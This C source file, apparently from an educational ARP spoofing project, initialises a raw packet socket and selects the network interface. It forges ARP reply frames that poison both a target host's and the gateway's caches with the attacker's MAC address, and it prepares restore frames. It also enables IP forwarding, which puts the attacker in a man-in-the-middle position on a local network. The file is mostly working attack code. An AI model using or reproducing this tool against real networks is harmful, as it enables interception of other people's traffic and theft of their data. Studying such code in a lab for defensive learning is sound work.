# include "arp_spoof.h"

static char *init_interface(t_data *data, uint8_t *dest_ip)
{
	struct ifaddrs	*ifa_list;
	struct ifaddrs	*ifa_ptr;

	ifa_list = NULL;
	char *iname = NULL;

	// Get the list of interfaces
	if (getifaddrs(&ifa_list) < 0)
		error_exit(data, "getifaddrs", true);
	
	// find ip and interface name
	for (ifa_ptr = ifa_list; ifa_ptr != NULL; ifa_ptr = ifa_ptr->ifa_next)
	{
		// only interested in ip (layer 3)
		if (ifa_ptr->ifa_addr->sa_family != AF_INET)
			continue;
		
		// Skip Interfaces with: no addr, no netmask, down interfaces
		if (!ifa_ptr->ifa_addr || !ifa_ptr->ifa_netmask
				|| !(ifa_ptr->ifa_flags & IFF_UP))
			continue;
		
		// determining which network interface should be used to reach the target IP
		struct sockaddr_in *sa_iface = (struct sockaddr_in *)ifa_ptr->ifa_addr;
		struct sockaddr_in *nm_iface = (struct sockaddr_in *)ifa_ptr->ifa_netmask;

		uint32_t target_ip;
		memcpy(&target_ip, dest_ip, 4);

		/*
			interface: 10.0.0.3 & 255.255.255.0 = 10.0.0.0
			target: 10.0.0.1 & 255.255.255.0 = 10.0.0.0 -> correct interface

			interface: 10.0.0.3 & 255.255.255.0 = 10.0.0.0
			target: 10.0.1.1 & 255.255.255.0 = 10.0.1.0 -> incorrect interface
		*/
		uint32_t networkid_target = target_ip & nm_iface->sin_addr.s_addr;
		uint32_t networkid_iface = sa_iface->sin_addr.s_addr & nm_iface->sin_addr.s_addr;

		if (networkid_target == networkid_iface)
		{
			if (!ifa_ptr->ifa_name)
				continue;
			iname = strdup(ifa_ptr->ifa_name);
			break;
		}
	}
	freeifaddrs(ifa_list);
	if (!iname)
		error_exit(data, "No suitable interface found.", false);
	printf("Found available interface %s to reach destination: ", iname);
	print_ip(dest_ip);
	return iname;
}

static void init_socket(t_data *data)
{
	struct timeval	tv;
	data->socket_fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (data->socket_fd < 0)
		error_exit(data, "socket", true);
	tv.tv_sec = 0;
	tv.tv_usec = 0;
	if (setsockopt(data->socket_fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) < 0)
		error_exit(data, "setsockopt SO_RCVTIMEO", true);
}

// Prepare sockaddr_ll: link-layer, out-of-band destination metadata for sendto()
static void init_sockaddr_ll(struct sockaddr_ll *dest_addr, const char *interface_name, uint8_t *dest_mac)
{
	dest_addr->sll_family   = AF_PACKET;
	dest_addr->sll_protocol = htons(ETH_P_ARP);
	dest_addr->sll_ifindex  = if_nametoindex(interface_name);
	dest_addr->sll_halen    = ETH_ALEN;
	memcpy(dest_addr->sll_addr, dest_mac, ETH_ALEN);
}

// Prepare Ethernet header and ARP reply payload (on-wire frame contents)
static void prepare_payload(uint8_t *attacker_mac, uint8_t *dest_mac, uint8_t *dest_ip, uint8_t *src_ip, uint8_t *payload)
{
	struct ethhdr *eth = (struct ethhdr *)payload;
	memcpy(eth->h_dest, dest_mac, ETH_ALEN);
	memcpy(eth->h_source, attacker_mac, ETH_ALEN);
	eth->h_proto = htons(ETH_P_ARP);

	t_arp_ip4v *arp = (t_arp_ip4v *)(payload + sizeof(struct ethhdr));
	arp->arphdr.ar_hrd = htons(ARPHRD_ETHER);
	arp->arphdr.ar_pro = htons(ETH_P_IP);
	arp->arphdr.ar_hln = ETH_ALEN;
	arp->arphdr.ar_pln = 4;
	arp->arphdr.ar_op  = htons(ARPOP_REPLY);

	// legitimate sender ip
	memcpy(arp->sender_ip, src_ip, 4);

	// Mac to spoof
	memcpy(arp->sender_mac, attacker_mac, ETH_ALEN);

	// legitimate dest ip, mac
	memcpy(arp->target_ip, dest_ip, 4);
	memcpy(arp->target_mac, dest_mac, ETH_ALEN);
}


void init_spoof(t_data *data)
{
    init_socket(data);
    data->target_iname = init_interface(data, data->target_ip);
	data->gate_iname = init_interface(data, data->gate_ip);
	init_sockaddr_ll(&data->target_addr, data->target_iname, data->target_mac);
	init_sockaddr_ll(&data->gate_addr, data->gate_iname, data->gate_mac);

	// attack
	prepare_payload(data->attacker_mac, data->target_mac, data->target_ip, data->gate_ip, data->target_payload);
	prepare_payload(data->attacker_mac, data->gate_mac, data->gate_ip, data->target_ip, data->gateway_payload);

	// restore
	prepare_payload(data->gate_mac, data->target_mac, data->target_ip, data->gate_ip, data->target_restore_payload);
	prepare_payload(data->target_mac, data->gate_mac, data->gate_ip, data->target_ip, data->gateway_restore_payload);

	// setup
	handle_forward(true);
	set_forward_policy(data, true);
}